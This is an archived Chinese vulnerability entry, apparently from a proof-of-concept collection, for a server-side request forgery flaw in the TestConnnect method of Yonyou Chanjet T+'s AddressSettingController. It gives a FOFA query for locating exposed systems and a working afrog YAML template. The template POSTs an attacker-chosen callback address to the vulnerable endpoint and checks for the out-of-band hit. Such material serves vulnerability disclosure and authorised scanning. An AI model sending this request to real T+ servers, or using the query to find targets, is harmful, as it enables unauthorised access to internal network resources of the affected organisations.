---
title: 'yongyou-changjietong-addresssettingcontroller-ssrf: 用友畅捷通AddressSettingController-SSRF漏洞'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: 用友畅捷通
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yongyou-changjietong-addresssettingcontroller-ssrf.yaml
biupoc_url: https://poc.biu.life/ti/pAwI8hTO31QYSIMGdTr15HlTpjLfSV3un0QxHRIDIvaoUsCU8uVohgGf1eQSYjKiiHXMJVvq_wez881gK1p5e6G_21Shh4kHm0XTp7URL484DDx5jziEHOzdX3Gc5VK6J6eaQUVSaeDAaRlGOCs
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%E7%95%85%E6%8D%B7%E9%80%9A-TPlus%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3ajaxpro%E5%AD%98%E5%9C%A8ssrf%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/0day-li/p/19007070
- https://cn-sec.com/archives/2578791.html
- https://ddpoc.com/DVB-2024-7735.html
- https://cn-sec.com/archives/1865353.html
- https://github.com/kk12-30/2025hvv
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
---

# yongyou-changjietong-addresssettingcontroller-ssrf: 用友畅捷通AddressSettingController-SSRF漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/pAwI8hTO31QYSIMGdTr15HlTpjLfSV3un0QxHRIDIvaoUsCU8uVohgGf1eQSYjKiiHXMJVvq_wez881gK1p5e6G_21Shh4kHm0XTp7URL484DDx5jziEHOzdX3Gc5VK6J6eaQUVSaeDAaRlGOCs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：用友畅捷通
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

在用友畅捷通T+系统中，AddressSettingController 的 TestConnnect 方法存在服务端请求伪造（SSRF）漏洞。攻击者可以利用该漏洞发送恶意请求，访问内部网络资源或敏感信息。fofa: app="畅捷通-TPlus"

## PoC

```yaml
id: yongyou-changjietong-addresssettingcontroller-ssrf

info:
  name: 用友畅捷通AddressSettingController-SSRF漏洞
  author: AVIC123
  severity: high
  verified: true
  description: |
    在用友畅捷通T+系统中，AddressSettingController 的 TestConnnect 方法存在服务端请求伪造（SSRF）漏洞。攻击者可以利用该漏洞发送恶意请求，访问内部网络资源或敏感信息。
    fofa: app="畅捷通-TPlus"
  reference:
    - https://cn-sec.com/archives/1865353.html
  tags: yongyou,ssrf
  created: 2025/08/29

set:
  oob: oob()
  oobHTTP: oob.HTTP
  hostname: request.url.host

rules:
  r0:
    request:
      method: POST
      path: /tplus/ajaxpro/Ufida.T.SM.UIP.UA.AddressSettingController,Ufida.T.SM.UIP.ashx?method=TestConnnect
      headers:
        Content-Type: application/json
      body: |
        {
        "address": "{{oobHTTP}}"
        }
    expression: response.status == 200 && oobCheck(oob, oob.ProtocolHTTP, 3)

expression: r0()
```

独立文件：[`pocs/2025/2025_yongyou-changjietong-addresssettingcontroller-ssrf-用友畅捷通addresssettingcontroller-ssrf漏洞.yaml`](../../pocs/2025/2025_yongyou-changjietong-addresssettingcontroller-ssrf-用友畅捷通addresssettingcontroller-ssrf漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yongyou-changjietong-addresssettingcontroller-ssrf.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%E7%95%85%E6%8D%B7%E9%80%9A-TPlus%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3ajaxpro%E5%AD%98%E5%9C%A8ssrf%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/0day-li/p/19007070
- https://cn-sec.com/archives/2578791.html
- https://ddpoc.com/DVB-2024-7735.html
- https://cn-sec.com/archives/1865353.html
- https://github.com/kk12-30/2025hvv
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
